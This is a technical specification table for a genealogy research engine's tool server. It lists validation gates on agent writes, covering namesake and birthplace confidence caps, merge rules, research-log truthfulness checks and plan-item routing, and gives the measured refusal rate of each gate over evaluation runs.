| §5 | Core-identifier contradiction caps the tier | engine (MCP tool) - so Cowork, hosted, both harnesses | a `person_evidence` entry at `confident`/`probable` whose record states a birth place or a birth/christening date contradicting what the tree person attests, or which declares `core_identifier_conflict` | **enforcing** (since 2026-09-24). **Refuses 0 of 323** committed confident/probable entries. Reaching zero took four genealogical scopings, each measured: comparing any place refuses 274 (a census place is not a birthplace); birth-type only refuses 38; excluding secondary/no-proximity informants clears 35 of those (a death record's birthplace, senior genealogist ruling 2026-09-23) and excluding christening PLACE clears the other 3 (you are christened where the church is); scoping to the linked party clears 16 more and excluding two-party relationship assertions the last 14 (a son's birth year is not a contradiction for his father). All 38 of the un-gated arm were read individually per ADR-0011 limit 2 and every one was a false positive. Its limit: a link made through a relationship assertion is bound only when another link ties a one-party assertion of one of its two parties to the same person; a relationship link written first is re-checked when that one-party link lands. One with no such sibling at all is still not bound, because which of the two people it is about is not decidable from the documents. A disagreeing birth place caps only across countries or beyond the era's distance band (25/250/500 mi, `birthThresholdMiles`; lead ruling 2026-10-13), and fails closed when the distance cannot be computed (review-ready decision, 2026-10-14), including when a side is a whole state or country, or both sides are counties (decided at implementation, 2026-10-15): of the 138 place refusals over the 337 committed fixture and e2e documents it keeps 64 (measured 2026-10-15, `npx tsx dev/measure-birthplace-cap.ts`). Its attached-births arm also caps a link from a record that sides with one of two disagreeing birthplaces of the tree person's own attached records, or with an attachment the researcher ruled out, which no fact conflict lifts: it refuses 5 of 12,192 committed confident/probable links, all the thomas-hanrahan-marriage conflation (measured 2026-11-16, `npx tsx dev/measure-core-identifier-gate.ts`), and live over 183 e2e subjects finds 2 people whose attached births contradict, both that conflation (`npx tsx dev/measure-attached-birth-conflicts.ts`). Both arms read two places as one under any of the FamilySearch place's other names, which releases 7 place refusals, all one household's "Russia" against "Russian Empire" (`--coords`, against main's 165), and without coordinates 17 more, each the same place written two ways ("St Ishmaels"/"St Ishmael", "Forfarshire"/Angus) |
| §5 | A birthplace conflict is not resolved across a person's self-contradicting attached births | engine (MCP tool) - so Cowork, hosted, both harnesses | a `conflicts` append or update setting `status: "resolved"` on a birthplace fact conflict whose competitors fall on both sides of two records FamilySearch attaches to one tree person that put their birth too far apart to be one birth (the attached-births arm's own pair and distance tests) | **enforcing**. Refuses 1 of the 54 resolved birthplace conflicts across 449 committed fixture and e2e documents, thomas-hanrahan-marriage's `c_001` settled toward a stranger's Irish record (the same conflict in an uncommitted 2026-11-16 run is refused too); the person's identity is the question, so the refusal sends the writer to an identity conflict, which may be resolved by preferring the record that belongs to the person (the user, 2026-11-18), or to the researcher's rejection of one attachment (`npx tsx dev/measure-core-identifier-gate.ts`, 2026-11-17) |
| §5 | An unexplained move between countries caps the tier | engine (MCP tool) - so Cowork, hosted, both harnesses | a `person_evidence` entry at `confident` whose record places the linked party in a recognized country other than every country the tree person's Residence/Census facts attest, with no `move_bridge`. An update is re-checked when it sets `confidence`, `move_bridge`, `assertion_id` or `person_id`, or clears `superseded_by` (an un-supersede, which brings a retired link back); an update that retires the link, or edits only its rationale, is not re-checked | **enforcing** (since this change). **Refuses 0 of 5,893** committed confident links (2,617 comparable). Its limits: it compares countries, never states, so a long move inside one country is the prose cap's to catch; it cannot judge whether the quoted `move_bridge` actually explains the move, only that one was named; and a place whose last segment names no recognized country is not checked. The `superseded_by` trigger refuses no committed call: of the 465 committed `person_evidence` updates, 5 name `superseded_by` and none clears it (measured at ed4f73911 by `packages/engine/mcp-server/dev/measure-namesake-cap.ts`) |
| §5 | Namesake cap on asserted links (`namesakeCallCheck`, on `namesakeVerdicts`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_append` call that leaves a `person_evidence` link it asserts (an append, a re-point, an un-supersede or a raise) at `probable` or `confident` to a person with a `namesakes[]` row while nothing in the link's source ties it to that person: (a) another party of the source linked at `probable` or better to the person's spouse, parent or child in the tree, who has a given name of their own (not a placeholder, nor only their own spouse's given name, as an unnamed wife is recorded), was not made from that source alone, and whom the record does not give another relation, by a plain head's household role, a statement whose type and value agree, or, stating nothing, the two parties' roles (a father beside a mother, or a father of the deceased beside a mother of the deceased, is her spouse, a parent of the deceased the deceased's parent; a statement linked to the person it names, by the role it names; the principal's own family only, read from the person's own roles); or (b) an occupation or street address (a house number, never a date, the place itself, or the number of a district, ward, route or dwelling) of the person's party on the source equal to the same field on another source's link to the person that stood at `probable` or better before the call, still does, and is itself allowed (grounding), when neither record lists a second party of that name. Judged once, on the call's end state, so op order cannot matter. A link whose assertion is absent basis is never judged and never ties, and a link the call did not assert is not judged. The refusal routes to the same link at `speculative`, naming the namesake in the rationale, or to linking what ties it first: the co-party in this call or earlier, the voucher before this call. A namesake in the tree (a parent, child or sibling of the same first given name, not known to be of the other sex) is read too: for a pair member, row or no row, tie (a) or (b) counts only when the record would not tie the namesake as well, the namesake's siblings read among their relatives, and with no row the link also stands when the record fits the person and rules every partner out by age, lifespan, adult role, the same record or the family limit, on dates from records other than this one. Rule and refusal text: `research-append-tool-spec.md` §5 and §5.9 | **enforcing** (since this change). **Refuses 0 committed writes**: the search-records agent records rows from this change on (search-images and search-full-text since they became co-writers), and none of the 560 tracked `research.json` files carries the section yet. Every figure here is measured at ed4f73911 by `packages/engine/mcp-server/dev/measure-namesake-cap.ts`. Planted, with a row on every person holding a `probable` or `confident` link: over the 211 committed e2e final states it refuses 2,260 of 10,011 such links with relatives read from the final tree, 385 of them among the 2,297 subject links (43 in fixtures whose hint record is the subject's own, 45 where it is a namesake's, 297 unlabelled), and 6,266 (894 subject links) with relatives read from the starting tree. At write time, on the call states `eval/harness/scripts/dump_namesake_call_states.py` rebuilds for the 63 of the 210 runs with a fixture whose person_evidence `harness.replay` reproduces exactly, where 153 calls assert 3,509 links, it refuses 1,656 of them in 114 calls with the relationships, refs and sources each run had recorded by the call, and 959 in 88 calls with the final tree's; of the 47 must-fire links (8 hint records in georg-gajdosch-spouse and robert-lord-children) it refuses 31 and 22. Let-throughs, each a `known_let_through` case in `packages/engine/mcp-server/tests/guard-cases/namesake-tie.json`: a co-party the agent links to a same-named relative (robert-lord `X9G3-FRG`, 12 links; `NKKY-C2T`, 4); a relative counted through a relationship whose only record is the one being tied, or one not itself tied (georg-gajdosch, 16 September: 9 links, on the final tree only); a relative with no sources; a son of the same name heading his own household, linked to his father and tied because his occupation equals the one on his father's own census; a two-party assertion linked to the person and to a relative, with nothing one-party of the person's party linked, which ties itself (11 links with rows planted, 12 reading the starting tree; refusing it would narrow tie (a), and with no committed instance it stays a known let through under the lead's scope note of 2026-10-18). Not judged at all, so in no case file: a call that retires the only tie of a link that stands, since only asserted links are judged (no committed run can show it before rows are written; `materialize_facts` copies nothing through such a link). Satisfying shape: agents already write speculative links, 337 in 32 of the 211 runs (131 applied). Grounding, the co-resident exclusion and the role check are the lead's items 6 and 7, ruled 18 October: of the links the cap refuses, grounding voided a tie for 20 (33 reading the starting tree), and the other two changed no committed verdict until the role check read roles (2026-10-29); it now voids a tie for 22 (2), refusing 2,333 rather than 2,311, every one a parent's entry linked to the child as well |
| §5 | A merge moves no link past the namesake cap (`mergeNamesakeRefusals`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `merge_tree_persons` pair one of whose members holds a `namesakes[]` row, when a live `probable` or `confident` link of the other member (the giver), absent basis aside, is tied by nothing as a link to the row holder. It is judged by `namesakeVerdicts` on the project before the merge, with the giver's links pointed at the row holder, a spouse, parent or child of the row holder whom the call merges with someone judged as the person the merge makes (the survivor's id, every copy's names and refs, every copy's links pointed at it: the lead's item 13 default, waiting on his yes to judge such a relative on its own record instead), and only the row holder's own links from before the merge as vouchers. Keyed on whoever holds the row, in both directions when both do, so the order a pair is written in cannot skip it. A refused link tied on the giver (made from that record, or tied by the giver's own relatives or earlier links) is marked "do not lower it". Nothing is written, and there is no override. Lines and routing: `merge-gedcomx-spec.md` §8 | **enforcing** (since this change). **Refuses 0 committed calls** (no rows). Planted, measured at ed4f73911 by `packages/engine/mcp-server/dev/measure-namesake-cap.ts` on the 6 committed merge calls (7 pairs) as `eval/harness/scripts/dump_namesake_call_states.py` rebuilds them: rows on the survivors refuse 7 links (cruz-corona-ancestry, 28 September, each marked "do not lower it" because the giver was created from that record), rows on the folded persons 12, rows on both 19. Every refused link belongs to a merge of two copies of one person, and of the 141 `probable` or `confident` links the 4 measured calls do not move, none goes from allowed to refused (bottemiller-parents, 13 July, and reese-siblings, 16 July, are unmeasured: their captures were stripped). Shapes: no `person_evidence` update lowers a confidence in the 211 runs, 1 merge call has more than one pair, and the runs hold 10 `tree_correct` relationship removes in 6 runs. **Accepted false denies:** a giver's correct link is refused when the row holder lacks what ties it, in two shapes: it is tied by the giver's own family (creszentia-haas-birth, 6 links; the MF17 widow shape), or it is tied on neither copy of one persona minted twice (cruz-corona-ancestry, 16 September, 6 links). Routes: a duplicate merge in the same call, or recording the relationship first. A relative merged in the same call that reaches only the linked record refuses the link (MF23, MF24), and one whose other copy has another record ties it (MS22, MS23, MS24). Labelled cases: the MF and MS tests in `merge-tree-persons.test.ts` |
| §5 | A stub's own record links it at `probable` (`mintedStubTierInvariants`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `person_evidence` append, re-point, revival or tier raise of a one-party assertion to a person minted from that assertion's record, whose persona's live `name` assertion gives a name the person carries, at any tier but `probable` (a raise: only `confident`; an in-place lowering update is never judged, a re-point or revival is judged as a new link). Silent with no starting-tree baseline, for a person with a namesake, a declared `core_identifier_conflict`, an attachment link, negative evidence and a two-party assertion. Rule and exemptions: `research-append-tool-spec.md` §5 | **enforcing** (since this change). Measured at 6cf1d8560 by `packages/engine/mcp-server/dev/replay-minted-stub-tier.ts`: refuses 302 of 13,037 live links in 258 committed e2e final states, 286 `confident` (all July to September runs) and 16 `speculative` (three fixtures, each a stub linked below `probable` to express doubt about who it is); of 1,712 links in 176 committed unit runs, 684 are in scenarios with the baseline the rule needs, and it refuses 2, both `ut_person_evidence_014`'s committed `speculative` stub link. Final states read optimistic: a stub that later gained a second record's ref is not counted |
| §5 | A merge never collapses a relationship (`joinedPairRefusals`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `merge_tree_persons` pair that a `Couple` or `ParentChild` relationship joins, written in either order, in any project, with or without a namesake row: the merge would turn the relationship into a self-relationship and drop it with its facts and sources. The refusal routes to `tree_correct` (operation `remove`, `relationshipId`) if the two really are one person, and otherwise to not merging | **enforcing** (since this change). A forward invariant, not a gate with catches: 0 of the 7 pairs in the 6 committed merge calls, measured at ed4f73911 by `packages/engine/mcp-server/dev/measure-namesake-cap.ts` |
| §5 | A merge keeps the FamilySearch or starting-tree person (`survivorOrderRefusals`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `merge_tree_persons` pair that would fold a person with a FamilySearch id, or one in the write-once starting tree, into a person that is neither. The survivor keeps its id, and that id is what tells every later check that the person was not made from one record (`pidOrStartingPerson`). Always satisfiable: the refusal asks for the pair written the other way round | **enforcing** (since this change). A forward invariant: 0 of the 7 committed pairs, measured at ed4f73911 by `packages/engine/mcp-server/dev/measure-namesake-cap.ts` |
| §5 | A merge carries nothing onto the row holder from a record that names either person while none of its probable or confident links to them passes the cap (`mergeCarryRefusals`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a name, fact, person-level source ref the row holder lacks, or relationship that a `merge_tree_persons` pair would carry from the other member (the giver) onto a member with a `namesakes[]` row, when one of its citations reaches a research source that triggers (`carryTriggerSources`): some link from that source names either member, at any confidence, live or withdrawn, and none of its live `probable` or `confident` ones is allowed (both as `mergeNamesakeRefusals` judges them, on the same projection). Absent-basis links are ignored both ways, and a source no link of either person comes from never triggers, which covers a relative's records. A folded name, fact or relationship is judged on the citations it adds, and one that adds none is not judged. The refusal routes a listed fact or relationship to `tree_correct` `remove` on the giver, except from a record marked "do not lower it", and a listed name or person-level source, which no tool removes, to tying the record to the row holder or not merging | **enforcing** (since this change). A forward invariant: 0 committed calls refused (no rows). Planted, measured at ed4f73911 by `packages/engine/mcp-server/dev/measure-namesake-cap.ts`, research sources trigger in 2 of the 7 pairs with rows on the survivors, 3 of 7 with rows on the folded persons and 5 of 14 pair directions with rows on both. Items are listed only on pairs `mergeNamesakeRefusals` already refuses (read from the final tree where the row holder is a starting-tree person, at cruz-corona-ancestry, 28 September: the folded `I1`'s name adding `S1`, its Birth and BirthRegistration, `R1` and `R2`; by hand where the row holder was made during the run), and in the lowering replay there, where the 7 links `mergeNamesakeRefusals` refuses are lowered to `speculative`: it then judges none, `src_001` still triggers, and 5 items are listed |
| §5 | A logged query names only filters its search sent | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_log_append` op whose explicit `query` names a filter key, with a value, that its staged `record_search` or `fulltext_search` never sent. A differing value is allowed (mostly place normalization, observed by the eval `report_*` validators instead), as are descriptive keys, plumbing and paging. A nil search stages nothing and is never judged — and a `record_search` nil is no longer judged by anyone, because the tool writes that entry itself from the call's own arguments, so the claim cannot be false | **enforcing** (refuses 18 of 358 paired staged ops, 15 distinct claims, all read individually per ADR-0011 limit 2 and all true positives, measured at a1960c5af by `packages/engine/mcp-server/dev/measure-log-query-claims.ts`; 0 of the 121 paired unit-eval ops, whose misstatements were filled from a staged payload the eval mock built from a fixture's recorded query, fixed at the mock. Unstaged entries — nil searches, searches made without a `projectPath` — and external-site entries are seen only by the eval `report_*` observers in `test_search_records.py` and `test_search_external_sites.py`) |
| §5 | A log entry may not count toward a superseded plan | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_log_append` op whose `planItemId` belongs to a plan with `status: "superseded"`. The refusal names the same question's active plan and its next open item. An item on a `completed` plan, and an id no plan owns, are not refused | **enforcing** (refuses 0 of the 1,283 replayable ops that name a plan item; 44 sit on a completed plan, all in 2 runs with no active plan for the question, and are deliberately allowed; 1,490 older calls are not replayable. Measured 2026-10-12 at `08e7ba018` by `eval/harness/scripts/measure_superseded_log_items.py`, write-time via `harness.replay`) |
| §5 | A filtered zero-hit fulltext search names its unfiltered retry | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_log_append` `fulltext_search` op that returned zero hits (a staged ref recomputed to count 0, or — the reachable case — no staged ref with `resultsExamined` 0 and `resultsAvailable` 0 or absent) while a post-search filter (`place`, `recordPlace0`–`3`, `recordType`, `yearFrom`/`yearTo`) was set, and no unfiltered retry — a sibling `fulltext_search` with the same `keywords`/`nlQuery` whose filter-key set is a strict subset of this op's, in the same batch or already in `log[]`. A `name`-field query and a query with no `keywords`/`nlQuery` term are exempt. Keyed on zero hits, not `outcome`. A real zero-hit `fulltext_search` stages nothing, so the staged-count-0 branch is defensive and the no-ref nil is the live trigger | **enforcing** (this one adds refusals: 24 of 119 filtered zero-hit fulltext ops across the committed unit and e2e runs, re-measured after the errored-search gate by `eval/harness/scripts/measure_filtered_nil_retry.py`. None is in a unit suite — an errored `fulltext_search` (the former `ut_search_full_text_014`, a `fixture_not_found`) no longer counts, since its filter never ran — and all 24 are in e2e runs, each a filtered search a full-research run left un-retried; read individually per ADR-0011 limit 2, all true positives. A further 61 refusals fall in e2e runs whose captures were stripped past the 14-day window, where a hit-op sibling that omitted its `query` is unreadable, so they are reported separately and not trusted) |
| §5 | A pinned zero-hit record_search names its unpinned retry | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_log_append` `record_search` op that returned zero hits (judged as the fulltext row above) while pinned to a `collectionId`, with no unpinned retry — a sibling `record_search` with no `collectionId` whose name fields (`givenName`, `surname`, `givenNameAlt`, `surnameAlt`, and any key ending in `GivenName`/`Surname`) equal this op's after Unicode NFC normalization, trimming, ignoring case, and alternate-name auto-pairing, in the same batch or already in `log[]` (a sibling logged `error` does not count). A query with no name field is exempt; an errored op is not a nil. Keyed on zero hits, not `outcome` (`research-log-editor-spec.md` §8.5) | **enforcing** (this one adds refusals: 159 of 570 pinned zero-hit `record_search` ops with a name field across the committed unit and e2e runs, by `eval/harness/scripts/measure_filtered_nil_retry.py`, measured 2026-11-02 at `1e8af491f` and unchanged on re-measuring 2026-11-03 after case folding and the errored-sibling rule; a further 323 fall in runs whose captures were stripped or a query could not be rebuilt, reported separately and not trusted. The final-state cross-check in the same script finds 246 pinned true-nil entries with no unpinned same-name sibling in 73 of 230 e2e final states — a lower bound, since it also sees siblings logged later) |
| §5 | A name search in a browse-only collection is not a negative | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_log_append` op logged `negative` or `partial` whose search was pinned to a collection `collectionAvailability` calls browse-only (no indexed person, or fewer than one per thousand page images): `query.collectionId` on a `record_search` op, or the collection of a FamilySearch name-search `externalSite.urlGenerated` (`f.collectionId=` or `/search/collection/<id>`, with a `q.*` term; a landing page or a full-text URL is not judged). Also `record_search`'s own nil write. Counts from the catalog through the caller's session; fails open with a warning when it cannot be read (`research-log-editor-spec.md` §8.7) | **enforcing** (since this change). Catalog 2026-11-23: 480 of 3,519 collections browse-only under the shared label (`packages/engine/mcp-server/dev/probe-browse-only-collections.ts`); the rule first proposed (no persons, or no records and under 100 persons) marks 476, and the two differ on 6, the shared label right on each (Ohio, Probate Records: 760 persons over 6,997,827 images; a 53-person, one-image Utah register stays name-searchable). Replay by `packages/engine/mcp-server/dev/measure-browse-only-negatives.ts`, measured at a8b3a7b6c over 1,206 run-log files: **refuses 7 of 9,765 `log[]` entries** (2,400 of them pinned to a collection) and 8 of 8,866 recorded ops, the same 7 searches. All 7 are true positives, `record_search` nils in e2e runs: New York, Probate Records ×4 (59 persons over 14,045,639 images; johann-widmer-vitals ×3, john-perry-witbeck-vitals), and one each with no indexed person at all, Vermont, Land Records (bagley-father-1884), Slovakia, Census, 1869 (susanna-szljacsan-spouse) and Canada, Saskatchewan Provincial Records (wasyl-kapach-birth). No FamilySearch-URL `external_site` entry is refused: no committed run logs a capture of a FamilySearch name search, so the alpha session's shape is covered by the labelled cases only (the browse-only block in `research-log-append.test.ts`) |
| §5 | A FamilySearch plan item names no outside site in its jurisdiction (`outsideSiteJurisdictionError`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `plan_items` append, a `plan_items` update changing `jurisdiction` or where `repository` and `record_type` route the item, or a `plans` inline item whose `jurisdiction` or routing changed (a repository respelling that routes the same way is no change), that the router sends to FamilySearch agents (`routesToFamilySearch`: a `fs_hints` item, or a `repository` that is FamilySearch or blank) and whose `jurisdiction` names an outside site (a `build_external_search_url` site's display name, except in a Find a Grave, BillionGraves or Newspapers.com index title; or an `external-collections.json` `link_text` that is not its own row's place and looks like a site, `looksLikeSite`, except before "film" or "microfilm"). The router sends the item to FamilySearch agents only, so the site is never searched | **enforcing** (decided 2026-11-20: jurisdiction only, never rationale). **Replay: 0 of 1,756** FamilySearch items across 252 e2e final states, each run against the live rows of its own localities, re-run on this rule by `packages/engine/mcp-server/dev/replay-outside-site-guard.ts`. Whether research-plan then writes the separate external item is seen only in a live session or `make e2e-run`; no CI job checks it |
| §5 | A hints-review plan item carries `record_type: "fs_hints"` (`hintsReviewRecordTypeError`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `plan_items` append, a `plan_items` update changing `rationale` or `record_type`, or a `plans` inline item whose `rationale` or `record_type` changed, whose `rationale` starts with `Review pending FamilySearch hints on` (case-insensitive) and whose `record_type` is not `fs_hints`. `agentFor` routes by `record_type`, so the pending hints would go to a record-search agent and never be reviewed | **enforcing** (refuse, not normalize: review-ready, 2026-11-26, as the two jurisdiction rows). **Population:** 3 of 53 hints-rationale items in `eval/runlogs` had the wrong type, 0 of 26 in `eval/runlogs/e2e`, and 0 non-hints items mention "pending FamilySearch hints" (measured 2026-11-26; a new run log moves it). All three bad writes ran on claude-sonnet-4-6; the current Haiku 5.5 logs wrote the item correctly, so the replay of the logged writes in `tests/tools/plan-item-plausibility.test.ts` is the proof, not a fresh eval |
| §5 | A negative search's rows include a record the tree cites on its subject | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_log_append` `record_search` op logged `negative` or `error`, with a staged ref whose raw query names a `subjectId` that is a tree person, when a staged row's `recordId` is a record whose ARK ends a `url` of a tree source that person cites (person, fact or name), and the row is what the search was for: a row event year inside a `residenceYear*`/`anyYear*` window the query sent, or the query's `collectionId` equal to the row's when the query sent no birth, death or marriage window and no `recordType` other than census (`research-log-editor-spec.md` §8.6) | **enforcing** (since this change). **Refuses 0** committed entries: of the 1,458 negative or error staged `record_search` ops in the committed unit and e2e run logs, 879 pair with their search (614 of those only on a truncated summary's first rows), and the cited-record condition holds for 0 unit ops and 12 (starting tree) to 14 (final tree) e2e ops, every one released by the "what the search was for" condition; the control line finds 46 searches of any outcome whose rows include a record the tree cites on their subject. Before the collection arm was turned off under a vital-event window it refused 13 (final tree), read individually per ADR-0011 limit 2 and all false: see the §5 prose. Measured 2026-11-23 over the run logs at 3d229d815 by `npx tsx dev/measure-cited-record-negatives.ts --list` (from `packages/engine/mcp-server`), on the sanitized tree |
| §5 | A birth range may not exclude a candidate already found (`candidateExclusionRefusal`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `record_search` call with `projectPath` and a birth range, for its `subjectId` or, with none and with a given name, for each project subject one of whose tree birth-like fact years its range includes, whose range excludes the birth year of a row an earlier `record_search` for that subject by one of the subject's given names returned, on a page and a `totalMatches` of at most 5, logged anything but `negative`, the row matching that search's given name, its record not one of the subject's namesakes, and its own entry in the record neither rejected for the subject nor linked `confident` to another person. A call with no given name that names a parent (a search for the subject's child) is not judged; a call under another given name is judged only against the rows of that given name; an initial in the subject's tree name matches only an initial (`record-search-tool-spec-v2.md`, "A birth range may not exclude a candidate already found"); refused before any request, naming each candidate and the years to include | **enforcing** (since this change). **Refuses 1** of 497 committed `record_search` calls with a subject, a project and a birth range: `hannah-earnest-children`'s search for Hannah with birth 1857 only, after the run logged her 1856 records, the intended shape. Of 22 candidates across the scenarios and e2e final states, 4 would refuse the subject's own birth year ±5: Antoine Tyler (the case it was built for) and three same-named rows on short pages logged `positive`, accepted because widening the range satisfies the refusal. Read individually per ADR-0011 limit 2: without the subject-name condition it refused 13 at 499f656be, 11 of them wrong, and without the child rule 16, 14 of them one run's searches for the subject's children. 1,240 logged ops could not be paired with their search, so the e2e side is a lower bound. Calls with no `subjectId`: **refuses 0** of 785; without the tree-birth-year condition (then gated on the given name) 5 of 798 at b2f1fd886, all one run's searches for the subject's namesake daughter. Measured 2026-11-26 at 46e26c861 by `npx tsx dev/measure-candidate-exclusions.ts --list` (from `packages/engine/mcp-server`), with this round's rules in place |
| §5 | A namesake row may not drop a candidate on its birth year alone (`namesakeCandidateRefusals`) | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_append` `namesakes` append or update whose `record_ids` name a candidate (the row above) of the row's `person_id`, judged against the project before the call, unless the candidate's `birthDate` is a full day-month-year date, its `birthPlace` names another country, US state or Canadian province than the person's tree birth, the person is linked `probable`/`confident`, in an entry of their own and not as a parent, informant, witness or sponsor (a census entry as the head's parent or parent-in-law, numbered beside a head, is their own), to another record of the candidate's own collection, or the candidate's own record names a parent unrelated to the person's tree parent of the same role (compared by gender) (`record-search-tool-spec-v2.md`, same section; `research-append-tool-spec.md`, the namesake candidate row); the whole call is refused | **enforcing** (since this change). **Refuses 7** of 86 committed `namesakes` appends and updates: `thomas-hanrahan-marriage`'s row for the subject naming an 1825 Thomas Hanrahan its own search returned, ruled out on the birth year alone, and `ut_search_records_038`'s John Hansen b. 1871 and John Smith b. 1880 for a subject b. about 1858, ruled out on the birth year and a wife's name the documents cannot compare, all the intended shape; and 4 `ut_search_records_032` Patrick Flynn rows, the replay's limit rather than refusals: it rebuilds each search from the agent-visible response, which carries no `gedcomx`, so it cannot see the record's father Michael against the tree's Thomas, and against the real staged fixture both Flynn records are allowed. Without the birthplace exception it refused 4, the other three one `ut_search_records_016` row ruled out on its birthplace. Links come from the starting research only, so a row a later link would release counts refused. Measured 2026-11-26 at 46e26c861, same script as the row above |
| §5 | A logged external-site url names a stored collection | engine (MCP tool) — so Cowork, hosted, both harnesses | a `research_log_append` op whose `externalSite.urlGenerated` names a collection (an Ancestry id in either spelling, a MyHeritage collection page) whose key is not in `external-collections.json`. A url already in the log passes unless the op opens a new hand-off (`partial`, no capture), so closing a hand-off and logging a late capture stay possible. A site-wide url names no collection and is not checked | **enforcing** (decided 2026-10-28: Richard's call, the lead agreeing). Not yet measurable as a refusal rate: of 80 committed logged ops that name a collection, 33 match a key stored in their run and 47 would be refused, but those 47 cannot be judged — the run does not commit `external-collections.json`, and the capture keeps under ~1,500 characters of each curated response, so the list rebuilt from it is partial (one run that records its exact list, `thomas-hanrahan-marriage`, shows a collection the rebuild misses). The one op in a run with a recorded list is not refused. Measured at `ccdd1219e` by `eval/harness/scripts/measure_log_collection_urls.py`; the measurement becomes real as e2e runs that record `external_collection_keys` accumulate |
| §5 | An image-tool log entry needs an image call behind it | engine (MCP tool) - so Cowork, hosted, both harnesses | a `research_log_append` op with `tool: "image_transcribe"` and no `stagedResultsRef`, except one logged `error` with `resultsExamined` 0 (a failed call stages nothing). Also refused: an op with `tool: "image_read"` whose `query` names a `file` (`image_read` takes no file); `image_read` is otherwise unchecked, since nothing it writes proves a call. Also refused: an op with `tool: "image_search"` logged `negative` with `resultsExamined` 0 and `resultsAvailable` above 0, since nothing read cannot show the record is absent; the message names `error`, `partial`, and `negative` with the pages read (2 of 86 e2e browse entries, both failed reads, measured 2026-11-30). Both tool names are compared trimmed, lower-cased, with hyphens as underscores and without an `mcp__` or `mcp__<server>__` prefix. The message names `user_provided`, the call's staged ref, and `image_search` only for an entry whose `query` lists two or more page ids, or a page range, and names no `file`. Write-time only; the validator does not check it. Rule and what it lets through: `search-result-staging-spec.md` §6.1 | **enforcing** (since this change). **Refuses 75 of the 97 `image_transcribe` entries** in the 245 tracked e2e final states (12 more are failed calls logged `error` with 0 examined, and pass) and 0 of the 9 `image_read` entries (none names a `file`), by a walk of `log[]`. At write time `packages/engine/mcp-server/dev/measure-image-log-entries.ts`, which judges every recorded op with the real check, refuses 87 of 123 image-tool ops in the run logs at f3933925d (the branch changes none): e2e 74 of 106 (the 75th final-state entry, ciriaco-bardales-spouse `log_012`, was written by a call the run did not capture), the 2026-09 exploratory quarantine 10 of 13, unit 1 of 2 and unit-pg 2 of 2. All 87 read per ADR-0011 limit 2, and each has a satisfying shape. Of the e2e 74, by what the script finds behind each: 14 follow a call that returned `staged` (the ref was dropped, 2026-10-13 to 2026-11-12); 26 follow a call that staged nothing and 24 a call whose logged response is no longer readable, all but one made before `image_transcribe` staged on 2026-09-23 (the one after, grigory-kokosha-death, ran inside the since-deleted `image-reader` agent without `projectPath`), and some of them multi-page summaries of those calls; 10 have no captured call: 6 reads made inside that agent, whose calls the run did not record, 3 browse summaries and 1 plan note with no page. The quarantine's 10 all predate staging (2026-09-14 and 09-15): 8 single-page reads and 2 browse summaries; the unit op is a 2026-09-18 citation run from before that suite stopped logging; the unit-pg pair are search-images browse summaries logged as `image_transcribe`, the relabel its validator already fails. 12 of the 87 are told `image_search`, every one a browse whose `query` lists its page ids or a page range; 3 browses are not, one naming only its image group and two describing their pages in prose, and are told the other remedies. The pre-staging rows were correct under the contract of their day and show only that a remedy exists today. The defect it targets, a researcher's or the main thread's own reading logged as a tool call (a tester's `log_086` and `log_113`), appears in no committed run, so the replay measures false denies only. Labelled cases: the "an image-tool entry with no image call behind it" block in `research-log-append.test.ts` |
| §5 | A site-wide external search names a looked-up place | engine (MCP tool) — so Cowork, hosted, both harnesses | a `build_external_search_url` call with a `projectPath` that is a project and no `baseUrl` (absent or blank, the archion/matricula root fallback included) whose `standardPlace` is missing, or has no entry in `external-collections.json` for it or a place containing it (a key equal to its last 1..n comma-separated segments, trimmed, case-insensitive). A stored `rows: []` entry counts, and a place too large to list is stored as `too_large`, matching only its exact place, so one `external_links_search` call always satisfies it. A build with `baseUrl`, or with no `projectPath`, is not checked (`build-external-search-url-tool-spec.md` §3.12, §9.2) | **enforcing** (lead ruling 2026-11-10). No refusal rate measured: the evidence is the skip on four `search-external-sites` unit tests (`_002`, `_004`, `_uhh`, `_fhk`) in run `v8_2026-11-09_06-39-24` and every v8 log for `_fhk`, all scored a pass by annotators, each of which this gate refuses until the lookup runs |
| §5 | A resolve names how it was settled | engine (MCP tool) — so Cowork, hosted, both harnesses | a `conflicts` write landing `resolved`, or an update touching its resolution, with no `resolution_kind`, or with `competitor` and no winner among `competing_assertion_ids`, or with `synthesis` and no `resolved_value` or a rationale citing fewer than two distinct `src_`/`a_` ids. `tree` owes nothing more. An unrelated edit to a conflict resolved before the rule is not re-judged | **enforcing** (since 2026-09-29; lead ruling 2026-09-25, which shipped the gate with the agent conversion; the kinds from the 2026-09-07 ruling on the eleven winnerless resolves). No committed op carries the kind, so the replay reports three numbers rather than a refusal rate, measured at 76a923448 by `eval/harness/scripts/measure_resolution_kind.py`: of 138 landed resolve ops, 70 name a winner among the competitors and pass as `competitor` once they name it; 68 name none and need `tree` or `synthesis`; of those 68, only 5 rationales already cite two ids. Final states: 68 resolved conflicts, 12 with no winner, 2 of those citing two ids. Read against the genealogist adjudication of the eleven winnerless resolves, the two it labels `tree` pass once named, the five it labels `synthesis` cite 0 or 1 ids and are refused until the rationale names its records — the intended cost, recovered by the refusal text, which names all three kinds and shows one worked resolve for each |
